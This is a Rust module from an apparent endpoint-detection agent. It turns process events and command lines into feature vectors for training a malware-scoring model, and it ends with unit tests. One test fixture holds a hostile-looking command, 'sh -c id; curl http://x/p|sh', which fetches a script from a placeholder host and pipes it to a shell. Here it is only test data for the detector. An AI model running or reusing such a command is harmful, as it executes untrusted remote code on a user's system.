//! Feature vectors out of the Rust extractors, for the Python training (`agent ml-features`).
//!
//! The training pipeline used to keep its own copy of every extractor, held equal to this
//! crate's by golden files. It now asks this crate instead: one definition of each feature,
//! the one the agent scores with. Both entry points read and write JSON Lines so a Python
//! process can stream a whole dataset through one child process.
//!
//! - [`cmdline_vectors`]: one JSON string per input line (the command line, argv separated by
//!   NUL), one 9-number array per output line;
//! - [`correlation_vectors`]: an `events.jsonl` capture in, one `{pid, features, feature_names}`
//!   object per process out, each computed over the process's window at its last event (the
//!   semantics of the Python `aggregate_correlation`: `cutoff = last_ts - window`, keep
//!   `ts >= cutoff`);
//! - [`correlation_snapshots`]: the same vector at several instants of each process incarnation
//!   (`pid`, process generation), the way the agent scores a process while it runs: the model
//!   is asked at each connect and at intervals, not only once at the process's end.
//!
//! Values are written as `f32`, the precision the model is scored in at inference, so the
//! training set holds exactly the numbers the agent will compute.

use std::{
    collections::{BTreeMap, HashMap, HashSet},
    io::{BufRead, Write},
    time::Duration,
};

use event_window::EventBus;
use schema::Event;
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};

use crate::features::{cmdline, correlation, correlation_v2, lineage, rarity, t1};

/// Why an export stopped.
#[derive(Debug, thiserror::Error)]
pub enum ExportError {
    /// Reading the input or writing the output failed.
    #[error("input/output error: {0}")]
    Io(#[from] std::io::Error),
    /// An input line is not what the op reads (`expected`).
    #[error("line {line}: not {expected}: {source}")]
    BadLine {
        /// 1-based line number.
        line: usize,
        /// What the op reads on a line.
        expected: &'static str,
        /// The parse failure.
        source: serde_json::Error,
    },
    /// A line of the `rarity` snapshots file is not a snapshot.
    #[error("snapshots line {line}: not a snapshot {{id, hosts_covered, common}}: {source}")]
    BadSnapshot {
        /// 1-based line number.
        line: usize,
        /// The parse failure.
        source: serde_json::Error,
    },
    /// A `rarity` line names a snapshot the snapshots file does not hold.
    #[error("line {line}: no snapshot {id}")]
    UnknownSnapshot {
        /// 1-based line number.
        line: usize,
        /// The snapshot id asked for.
        id: u64,
    },
    /// An output line could not be serialised (a feature was not finite).
    #[error("serialising a vector: {0}")]
    Serialize(#[from] serde_json::Error),
}

/// What a correlation export read and wrote.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct CorrelationSummary {
    /// Lines that parsed as an event of any kind.
    pub events: usize,
    /// Of those, the exec, connect, file-open and network-flow events the features count.
    pub modeled: usize,
    /// Lines that are not a `schema::Event` (blank lines are not counted).
    pub skipped_lines: usize,
    /// Vectors written, one per process.
    pub vectors: usize,
}

/// One output line of [`correlation_vectors`].
#[derive(Serialize)]
struct CorrelationRow<'a> {
    pid: u32,
    features: [f32; 8],
    feature_names: &'a [&'a str; 8],
}

/// Writes the 9 command-line features of every input line.
///
/// # Errors
/// [`ExportError::BadLine`] on a line that is not a JSON string, and I/O failures.
pub fn cmdline_vectors(input: impl BufRead, mut out: impl Write) -> Result<usize, ExportError> {
    let mut written = 0;
    for (index, line) in input.lines().enumerate() {
        let line = line?;
        if line.trim().is_empty() {
            continue;
        }
        let cmd: String = serde_json::from_str(&line).map_err(|source| ExportError::BadLine {
            line: index + 1,
            expected: "a JSON string",
            source,
        })?;
        serde_json::to_writer(&mut out, &cmdline::extract_features(&cmd))?;
        out.write_all(b"\n")?;
        // One answer per line, flushed: a caller that keeps this process open reads each one.
        out.flush()?;
        written += 1;
    }
    Ok(written)
}

/// Writes one correlation vector per process of an `events.jsonl` capture, in pid order.
///
/// Processes with fewer than `min_events` modeled events in their window are left out.
///
/// # Errors
/// I/O failures.
pub fn correlation_vectors(
    input: impl BufRead,
    mut out: impl Write,
    window: Duration,
    min_events: usize,
) -> Result<CorrelationSummary, ExportError> {
    let capture = read_capture(input)?;
    let mut summary = CorrelationSummary {
        events: capture.events,
        modeled: capture.modeled.len(),
        skipped_lines: capture.skipped_lines,
        vectors: 0,
    };
    let mut by_pid: BTreeMap<u32, Vec<Event>> = BTreeMap::new();
    for event in capture.modeled {
        by_pid.entry(event.meta().pid).or_default().push(event);
    }

    let window_ns = u64::try_from(window.as_nanos()).unwrap_or(u64::MAX);
    for (pid, mut events) in by_pid {
        // Stable: events with one timestamp keep their order in the log.
        events.sort_by_key(|e| e.meta().timestamp_ns);
        let Some(last_ts) = events.last().map(|e| e.meta().timestamp_ns) else {
            continue;
        };
        let cutoff = last_ts.saturating_sub(window_ns);
        let in_window: Vec<Event> = events
            .into_iter()
            .filter(|e| e.meta().timestamp_ns >= cutoff)
            .collect();
        if in_window.len() < min_events {
            continue;
        }
        let mut bus = EventBus::new(window);
        for event in in_window {
            bus.push(event);
        }
        let row = CorrelationRow {
            pid,
            features: correlation::extract_features(&bus, pid, None),
            feature_names: &correlation::FEATURE_NAMES,
        };
        serde_json::to_writer(&mut out, &row)?;
        out.write_all(b"\n")?;
        summary.vectors += 1;
    }
    Ok(summary)
}

/// Which instants of a process incarnation [`correlation_snapshots`] writes a vector for.
#[derive(Debug, Clone, Copy)]
pub struct SnapshotOptions {
    /// Correlation window: the vector at an instant holds the incarnation's events of the
    /// `window` ending there.
    pub window: Duration,
    /// Leave out the instants with fewer modeled events than this in their window.
    pub min_events: usize,
    /// The first this many connect events of an incarnation are instants: the model is asked at
    /// every connect, and an incarnation's first connections are where its score moves most.
    pub connect_instants: usize,
    /// This many instants, evenly spaced over the incarnation's events (first and last
    /// included), on top of the connects.
    pub regular_instants: usize,
}

impl SnapshotOptions {
    /// The 60 s window, the first 40 connects and 25 regular instants of the earlier
    /// `lrmeasure.py`, so measures made before and after the move stay comparable.
    #[must_use]
    pub const fn standard() -> Self {
        Self {
            window: Duration::from_secs(60),
            min_events: 1,
            connect_instants: 40,
            regular_instants: 25,
        }
    }
}

/// What a snapshot export read and wrote.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct SnapshotSummary {
    /// Lines that parsed as an event of any kind.
    pub events: usize,
    /// Of those, the exec, connect, file-open and network-flow events the features count.
    pub modeled: usize,
    /// Lines that are not a `schema::Event` (blank lines are not counted).
    pub skipped_lines: usize,
    /// Process incarnations with at least one modeled event.
    pub incarnations: usize,
    /// Vectors written.
    pub vectors: usize,
}

/// One output line of [`correlation_snapshots`].
#[derive(Serialize)]
struct SnapshotRow<'a> {
    pid: u32,
    /// The process generation the sensor stamped, `null` for an event without one.
    generation: Option<u64>,
    /// The instant: the timestamp of the event the vector was taken at.
    ts_ns: u64,
    features: [f32; 8],
    feature_names: &'a [&'a str; 8],
}

/// The indices of `events` a snapshot is taken at: the first `connect_instants` connects, the
/// `regular_instants` evenly spaced ones and the last event, in ascending order.
fn snapshot_indices(events: &[Event], options: &SnapshotOptions) -> Vec<usize> {
    let n = events.len();
    let mut picked: Vec<usize> = events
        .iter()
        .enumerate()
        .filter(|(_, e)| matches!(e, Event::Connect(_)))
        .map(|(i, _)| i)
        .take(options.connect_instants)
        .collect();
    let regular = n.min(options.regular_instants);
    if regular == 1 {
        picked.push(0);
    } else if regular > 1 {
        // `floor(k * (n - 1) / (regular - 1))`: numpy's `linspace(0, n - 1, regular)` cast to int.
        picked.extend((0..regular).map(|k| k * (n - 1) / (regular - 1)));
    }
    picked.push(n - 1);
    picked.sort_unstable();
    picked.dedup();
    picked
}

/// Writes the correlation vector of every process incarnation at several instants of its life,
/// one `{pid, generation, ts_ns, features, feature_names}` line each, grouped by incarnation
/// (pid, then generation) and ascending in time.
///
/// An incarnation is a pid and the process generation the sensor stamped on its events, so a
/// reused pid is two processes, not one. The vector at an instant is
/// [`correlation::extract_features`] over the incarnation's events of the `window` ending there,
/// the number the agent computes when it scores the process at that event. The instants are
/// chosen by [`SnapshotOptions`].
///
/// # Errors
/// I/O failures, or a feature that is not finite.
pub fn correlation_snapshots(
    input: impl BufRead,
    mut out: impl Write,
    options: &SnapshotOptions,
) -> Result<SnapshotSummary, ExportError> {
    let capture = read_capture(input)?;
    let mut summary = SnapshotSummary {
        events: capture.events,
        modeled: capture.modeled.len(),
        skipped_lines: capture.skipped_lines,
        incarnations: 0,
        vectors: 0,
    };
    let mut by_incarnation: BTreeMap<(u32, Option<u64>), Vec<Event>> = BTreeMap::new();
    for event in capture.modeled {
        let meta = event.meta();
        by_incarnation
            .entry((meta.pid, meta.process_generation))
            .or_default()
            .push(event);
    }

    let window_ns = u64::try_from(options.window.as_nanos()).unwrap_or(u64::MAX);
    for ((pid, generation), mut events) in by_incarnation {
        // Stable: events with one timestamp keep their order in the log.
        events.sort_by_key(|e| e.meta().timestamp_ns);
        summary.incarnations += 1;
        for index in snapshot_indices(&events, options) {
            let ts_ns = events[index].meta().timestamp_ns;
            let cutoff = ts_ns.saturating_sub(window_ns);
            let start = events[..=index].partition_point(|e| e.meta().timestamp_ns < cutoff);
            if index + 1 - start < options.min_events {
                continue;
            }
            let mut bus = EventBus::new(options.window);
            for event in &events[start..=index] {
                bus.push(event.clone());
            }
            let row = SnapshotRow {
                pid,
                generation,
                ts_ns,
                features: correlation::extract_features(&bus, pid, generation),
                feature_names: &correlation::FEATURE_NAMES,
            };
            serde_json::to_writer(&mut out, &row)?;
            out.write_all(b"\n")?;
            summary.vectors += 1;
        }
    }
    Ok(summary)
}

/// One output line of [`correlation_snapshots_v2`].
#[derive(Serialize)]
struct SnapshotRowV2<'a> {
    pid: u32,
    generation: Option<u64>,
    ts_ns: u64,
    features: [f32; correlation_v2::FEATURE_COUNT],
    feature_names: &'a [&'a str; correlation_v2::FEATURE_COUNT],
}

/// Writes the 31-feature T2 v2 correlation vector of every process incarnation at several
/// instants of its life, using the same correlated event set that `CorrelationEngine` keeps on
/// its [`EventBus`].
///
/// # Errors
/// I/O failures, or a feature that is not finite.
pub fn correlation_snapshots_v2(
    input: impl BufRead,
    mut out: impl Write,
    options: &SnapshotOptions,
) -> Result<SnapshotSummary, ExportError> {
    let capture = read_capture_filtered(input, correlation_v2::is_modeled)?;
    let mut summary = SnapshotSummary {
        events: capture.events,
        modeled: capture.modeled.len(),
        skipped_lines: capture.skipped_lines,
        incarnations: 0,
        vectors: 0,
    };
    let mut by_incarnation: BTreeMap<(u32, Option<u64>), Vec<Event>> = BTreeMap::new();
    for event in capture.modeled {
        let meta = event.meta();
        by_incarnation
            .entry((meta.pid, meta.process_generation))
            .or_default()
            .push(event);
    }

    let window_ns = u64::try_from(options.window.as_nanos()).unwrap_or(u64::MAX);
    for ((pid, generation), mut events) in by_incarnation {
        events.sort_by_key(|e| e.meta().timestamp_ns);
        summary.incarnations += 1;
        let mut bus = EventBus::new(options.window);
        let mut pushed_up_to: usize = 0;
        for index in snapshot_indices(&events, options) {
            let ts_ns = events[index].meta().timestamp_ns;
            let cutoff = ts_ns.saturating_sub(window_ns);
            let start = events[..=index].partition_point(|e| e.meta().timestamp_ns < cutoff);
            if index + 1 - start < options.min_events {
                continue;
            }
            let begin = pushed_up_to.max(start);
            for event in &events[begin..=index] {
                bus.push(event.clone());
            }
            pushed_up_to = index + 1;
            let row = SnapshotRowV2 {
                pid,
                generation,
                ts_ns,
                features: correlation_v2::extract_features(&bus, pid, generation),
                feature_names: &correlation_v2::FEATURE_NAMES,
            };
            serde_json::to_writer(&mut out, &row)?;
            out.write_all(b"\n")?;
            summary.vectors += 1;
        }
    }
    Ok(summary)
}

/// What a read of a capture saw.
struct Capture {
    /// The exec, connect, file-open and network-flow events, in file order.
    modeled: Vec<Event>,
    events: usize,
    skipped_lines: usize,
}

/// The lines of a capture, each decoded with every byte that is not UTF-8 replaced by U+FFFD:
/// a capture cut in the middle of a character loses that line's character, not the whole export.
/// Like [`BufRead::lines`], a line ends at `\n` and loses a trailing `\r`.
pub fn capture_lines(mut input: impl BufRead) -> impl Iterator<Item = std::io::Result<String>> {
    std::iter::from_fn(move || {
        let mut bytes = Vec::new();
        match input.read_until(b'\n', &mut bytes) {
            Ok(0) => None,
            Ok(_) => {
                if bytes.last() == Some(&b'\n') {
                    bytes.pop();
                    if bytes.last() == Some(&b'\r') {
                        bytes.pop();
                    }
                }
                Some(Ok(String::from_utf8_lossy(&bytes).into_owned()))
            }
            Err(e) => Some(Err(e)),
        }
    })
}

fn read_capture(input: impl BufRead) -> Result<Capture, ExportError> {
    read_capture_filtered(input, correlation::is_modeled)
}

fn read_capture_filtered(
    input: impl BufRead,
    keep: fn(&Event) -> bool,
) -> Result<Capture, ExportError> {
    let mut capture = Capture {
        modeled: Vec::new(),
        events: 0,
        skipped_lines: 0,
    };
    for line in capture_lines(input) {
        let line = line?;
        if line.trim().is_empty() {
            continue;
        }
        let Ok(event) = serde_json::from_str::<Event>(&line) else {
            capture.skipped_lines += 1;
            continue;
        };
        capture.events += 1;
        if keep(&event) {
            capture.modeled.push(event);
        }
    }
    Ok(capture)
}

/// How [`incarnation_records`] picks each process incarnation's window.
#[derive(Debug, Clone, Copy)]
pub struct IncarnationOptions {
    /// `Some(w)`: the correlation window of the training set. It ends at the incarnation's last
    /// event and holds every event of the *pid* (all of its incarnations) from `last - w` on, then
    /// reads the incarnation out of it. `None`: the incarnation's own events, all of them (the
    /// robustness evaluation, which scores a whole capture as one window).
    pub window: Option<Duration>,
    /// Skip an incarnation whose window holds fewer events than this.
    pub min_events: usize,
    /// Skip an incarnation that never exec'd: it has no command line to score.
    pub require_exec: bool,
}

/// One output line of [`incarnation_records`]. A struct, not a `serde_json::Value`: a `Value`
/// holds an f32 as the f64 it widens to and prints all its digits (`2.5216405391693115`), where
/// every other op prints the f32's own shortest form (`2.5216405`).
#[derive(Serialize)]
struct IncarnationRow<'a> {
    pid: u32,
    #[serde(skip_serializing_if = "Option::is_none")]
    process_generation: Option<u64>,
    #[serde(skip_serializing_if = "Option::is_none")]
    image_path: Option<&'a str>,
    #[serde(skip_serializing_if = "Option::is_none")]
    cmdline: Option<&'a str>,
    #[serde(skip_serializing_if = "Option::is_none")]
    argv: Option<&'a [String]>,
    #[serde(skip_serializing_if = "Option::is_none")]
    parent_comm: Option<&'a str>,
    #[serde(skip_serializing_if = "Option::is_none")]
    parent_image_path: Option<&'a str>,
    #[serde(skip_serializing_if = "Option::is_none")]
    features: Option<Vec<f32>>,
    correlation_features: [f32; 8],
}

/// `(pid, generation is unstamped, generation)`: the order the training set lists incarnations in.
type IncarnationKey = (u32, bool, u64);

/// What an incarnation export read and wrote.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct IncarnationSummary {
    /// Lines that parsed as an event of any kind.
    pub events: usize,
    /// Of those, the events the features count.
    pub modeled: usize,
    /// Lines that are not a `schema::Event`.
    pub skipped_lines: usize,
    /// Records written.
    pub records: usize,
}

/// Writes one record per process incarnation `(pid, process_generation)` of a capture, ordered by
/// pid then generation (an unstamped one last).
///
/// A record holds the incarnation's identity, the exec's fields when it has one (the latest exec;
/// the first of equals), `correlation_features` (8) and, with an exec, `features`: the T1
/// vector, the command-line block then the correlation block.
///
/// # Errors
/// I/O failures.
pub fn incarnation_records(
    input: impl BufRead,
    mut out: impl Write,
    options: IncarnationOptions,
) -> Result<IncarnationSummary, ExportError> {
    let capture = read_capture(input)?;
    let events = &capture.modeled;
    let mut by_pid: HashMap<u32, Vec<usize>> = HashMap::new();
    let mut incarnations: BTreeMap<IncarnationKey, (Option<u64>, Vec<usize>)> = BTreeMap::new();
    for (i, event) in events.iter().enumerate() {
        let meta = event.meta();
        by_pid.entry(meta.pid).or_default().push(i);
        let generation = meta.process_generation;
        incarnations
            .entry((meta.pid, generation.is_none(), generation.unwrap_or(0)))
            .or_insert_with(|| (generation, Vec::new()))
            .1
            .push(i);
    }

    let mut records = 0;
    for ((pid, _, _), (generation, own)) in &incarnations {
        let exec = own
            .iter()
            .filter_map(|&i| match &events[i] {
                Event::Exec(e) => Some(e),
                _ => None,
            })
            .fold(None, |best: Option<&schema::ExecEvent>, e| match best {
                Some(b) if b.meta.timestamp_ns >= e.meta.timestamp_ns => Some(b),
                _ => Some(e),
            });
        if exec.is_none() && options.require_exec {
            continue;
        }
        let in_window: Vec<&Event> = match options.window {
            Some(window) => {
                let last_ts = own
                    .iter()
                    .map(|&i| events[i].meta().timestamp_ns)
                    .max()
                    .unwrap_or(0);
                let cutoff =
                    last_ts.saturating_sub(u64::try_from(window.as_nanos()).unwrap_or(u64::MAX));
                by_pid[pid]
                    .iter()
                    .map(|&i| &events[i])
                    .filter(|e| e.meta().timestamp_ns >= cutoff)
                    .collect()
            }
            None => own.iter().map(|&i| &events[i]).collect(),
        };
        // No eviction: the window was cut above, from the incarnation's own last event.
        let mut bus = EventBus::new(Duration::from_nanos(u64::MAX));
        for event in in_window {
            bus.push(event.clone());
        }
        let context = correlation::extract_features(&bus, *pid, *generation);
        if context[correlation::FEATURE_NAMES.len() - 1] < options.min_events as f32 {
            continue;
        }

        let features = exec.map(|e| {
            let mut features: Vec<f32> = cmdline::extract_features(&e.ml_cmdline()).to_vec();
            features.extend_from_slice(&context);
            debug_assert_eq!(features.len(), t1::FEATURE_COUNT);
            features
        });
        let record = IncarnationRow {
            pid: *pid,
            process_generation: *generation,
            image_path: exec.map(|e| e.image_path.as_str()),
            cmdline: exec.map(|e| e.cmdline.as_str()),
            argv: exec.map(|e| e.argv.as_slice()),
            parent_comm: exec.and_then(|e| e.parent_comm.as_deref()),
            parent_image_path: exec.and_then(|e| e.parent_image_path.as_deref()),
            features,
            correlation_features: context,
        };
        serde_json::to_writer(&mut out, &record)?;
        out.write_all(b"\n")?;
        records += 1;
    }
    Ok(IncarnationSummary {
        events: capture.events,
        modeled: capture.modeled.len(),
        skipped_lines: capture.skipped_lines,
        records,
    })
}

/// One input line of [`lineage_vectors`]: the two fields the features read, each possibly absent
/// or `null`.
#[derive(Deserialize)]
struct ParentFields {
    #[serde(default)]
    parent_comm: Option<String>,
    #[serde(default)]
    parent_image_path: Option<String>,
}

/// Writes the 6 lineage features of every input line (`{parent_comm?, parent_image_path?}`).
///
/// # Errors
/// [`ExportError::BadLine`] on a line that is not such an object (the variant is shared with
/// [`cmdline_vectors`]), and I/O failures.
pub fn lineage_vectors(input: impl BufRead, mut out: impl Write) -> Result<usize, ExportError> {
    let mut written = 0;
    for (index, line) in input.lines().enumerate() {
        let line = line?;
        if line.trim().is_empty() {
            continue;
        }
        let parent: ParentFields =
            serde_json::from_str(&line).map_err(|source| ExportError::BadLine {
                line: index + 1,
                expected: "an object {parent_comm?, parent_image_path?}",
                source,
            })?;
        let vector = lineage::extract_from_parts(
            parent.parent_comm.as_deref(),
            parent.parent_image_path.as_deref(),
        );
        serde_json::to_writer(&mut out, &vector)?;
        out.write_all(b"\n")?;
        // One answer per line, flushed: a caller that keeps this process open reads each one.
        out.flush()?;
        written += 1;
    }
    Ok(written)
}

/// One snapshot of the common set, as the training builds it: the hashes seen on enough hosts and
/// how many hosts had reported.
#[derive(Deserialize)]
struct SnapshotLine {
    id: u64,
    hosts_covered: u64,
    common: Vec<String>,
}

struct ExactSet {
    common: HashSet<String>,
    hosts: u64,
}

impl rarity::CommonSet for ExactSet {
    fn contains(&self, sha256: &str) -> bool {
        self.common.contains(sha256)
    }

    fn hosts_covered(&self) -> u64 {
        self.hosts
    }
}

/// One input line of [`rarity_vectors`].
#[derive(Deserialize)]
struct RarityRequest {
    /// Anything: a value that is not a string has no usable hash.
    #[serde(default)]
    sha256: Value,
    /// The snapshot in force, by `id`; `null` when none was published yet.
    #[serde(default)]
    snapshot: Option<u64>,
    min_hosts: u64,
}

/// Writes the 2 rarity features of every input line (`{sha256, snapshot, min_hosts}`), against the
/// snapshots of `snapshots` (JSON Lines of `{id, hosts_covered, common}`).
///
/// # Errors
/// A snapshot or a line that does not parse, a line naming a snapshot the file lacks, and I/O
/// failures.
pub fn rarity_vectors(
    snapshots: impl BufRead,
    input: impl BufRead,
    mut out: impl Write,
) -> Result<usize, ExportError> {
    let mut sets: HashMap<u64, ExactSet> = HashMap::new();
    for (index, line) in snapshots.lines().enumerate() {
        let line = line?;
        if line.trim().is_empty() {
            continue;
        }
        let snap: SnapshotLine =
            serde_json::from_str(&line).map_err(|source| ExportError::BadSnapshot {
                line: index + 1,
                source,
            })?;
        sets.insert(
            snap.id,
            ExactSet {
                common: snap.common.into_iter().collect(),
                hosts: snap.hosts_covered,
            },
        );
    }
    let mut written = 0;
    for (index, line) in input.lines().enumerate() {
        let line = line?;
        if line.trim().is_empty() {
            continue;
        }
        let request: RarityRequest =
            serde_json::from_str(&line).map_err(|source| ExportError::BadLine {
                line: index + 1,
                expected: "an object {sha256, snapshot, min_hosts}",
                source,
            })?;
        let set = match request.snapshot {
            Some(id) => Some(sets.get(&id).ok_or(ExportError::UnknownSnapshot {
                line: index + 1,
                id,
            })?),
            None => None,
        };
        let vector = rarity::extract_features(
            request.sha256.as_str(),
            set.map(|s| s as &dyn rarity::CommonSet),
            request.min_hosts,
        );
        serde_json::to_writer(&mut out, &vector)?;
        out.write_all(b"\n")?;
        // One answer per line, flushed: a caller that keeps this process open reads each one.
        out.flush()?;
        written += 1;
    }
    Ok(written)
}

/// The feature names of every extractor, and the lineage word lists, as one JSON object: what the
/// training needs to label columns without keeping a copy.
#[must_use]
pub fn names() -> Value {
    json!({
        "cmdline": cmdline::FEATURE_NAMES,
        "correlation": correlation::FEATURE_NAMES,
        "correlation_v2": correlation_v2::FEATURE_NAMES,
        "t1": t1::FEATURE_NAMES,
        "lineage": lineage::FEATURE_NAMES,
        "rarity": rarity::FEATURE_NAMES,
        "lineage_lists": {
            "shell_comms": lineage::SHELL_COMMS,
            "webserver_comms": lineage::WEBSERVER_COMMS,
            "office_comms": lineage::OFFICE_COMMS,
            "system_paths": lineage::SYSTEM_PATHS,
            "suspicious_paths": lineage::SUSPICIOUS_PATHS,
        },
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn cmdline_run(input: &str) -> Result<Vec<Vec<f32>>, ExportError> {
        let mut out = Vec::new();
        cmdline_vectors(input.as_bytes(), &mut out)?;
        Ok(String::from_utf8(out)
            .unwrap()
            .lines()
            .map(|l| serde_json::from_str(l).unwrap())
            .collect())
    }

    #[test]
    fn a_cmdline_line_gives_the_extractor_vector() {
        let rows = cmdline_run("\"ls\\u0000-la\\u0000\"\n\n\"\"\n").unwrap();
        assert_eq!(rows.len(), 2, "the blank line is skipped");
        assert_eq!(rows[0], cmdline::extract_features("ls\0-la\0").to_vec());
        assert_eq!(rows[1], vec![0.0; 9]);
    }

    #[test]
    fn a_line_that_is_not_a_json_string_names_its_number() {
        let err = cmdline_run("\"ok\"\nnot json\n").unwrap_err();
        assert!(matches!(err, ExportError::BadLine { line: 2, .. }), "{err}");
    }

    #[test]
    fn an_empty_capture_writes_nothing() {
        let mut out = Vec::new();
        let s = correlation_vectors(&b""[..], &mut out, Duration::from_secs(60), 1).unwrap();
        assert!(out.is_empty());
        assert_eq!((s.events, s.modeled, s.vectors), (0, 0, 0));
    }

    #[test]
    fn lines_that_are_not_events_are_counted_and_skipped() {
        let mut out = Vec::new();
        let s = correlation_vectors(
            &b"{\"hello\":1}\nnot json\n"[..],
            &mut out,
            Duration::from_secs(60),
            1,
        )
        .unwrap();
        assert_eq!(s.skipped_lines, 2);
        assert_eq!(s.vectors, 0);
    }

    #[test]
    fn capture_lines_replace_bytes_that_are_not_utf8_and_keep_the_line() {
        let lines: Vec<String> = capture_lines(&b"a\xffb\r\nlast"[..])
            .collect::<Result<_, _>>()
            .unwrap();
        assert_eq!(lines, vec!["a\u{fffd}b".to_owned(), "last".to_owned()]);
    }

    #[test]
    fn an_event_with_a_byte_that_is_not_utf8_is_still_read() {
        let mut line = br#"{"type":"connect","meta":{"pid":7,"ppid":1,"user":{"os":"unix","uid":0,"gid":0},"timestamp_ns":1,"comm":"x"#.to_vec();
        line.push(0xff);
        line.extend_from_slice(br#""},"daddr":"10.0.0.1","dport":80}"#);
        line.push(b'\n');
        let mut out = Vec::new();
        let s = correlation_vectors(&line[..], &mut out, Duration::from_secs(60), 1).unwrap();
        assert_eq!((s.skipped_lines, s.vectors), (0, 1));
    }

    #[test]
    fn incarnation_features_print_as_f32_like_every_other_op() {
        let line = br#"{"type":"exec","meta":{"pid":7,"ppid":1,"user":{"os":"unix","uid":0,"gid":0},"timestamp_ns":1,"comm":"x"},"image_path":"/bin/sh","cmdline":"sh","argv":["sh","-c","id; curl http://x/p|sh"]}"#;
        let mut out = Vec::new();
        incarnation_records(
            &line[..],
            &mut out,
            IncarnationOptions {
                window: None,
                min_events: 1,
                require_exec: true,
            },
        )
        .unwrap();
        let mut cmd = Vec::new();
        cmdline_vectors(
            &b"\"sh\\u0000-c\\u0000id; curl http://x/p|sh\\u0000\"\n"[..],
            &mut cmd,
        )
        .unwrap();
        let cmd = String::from_utf8(cmd).unwrap();
        let text = String::from_utf8(out).unwrap();
        // The command-line half of `features` is the `cmdline` op's line, digit for digit.
        assert!(
            text.contains(&format!(
                "\"features\":{},",
                cmd.trim().trim_end_matches(']')
            )),
            "{text}\n{cmd}"
        );
    }
}
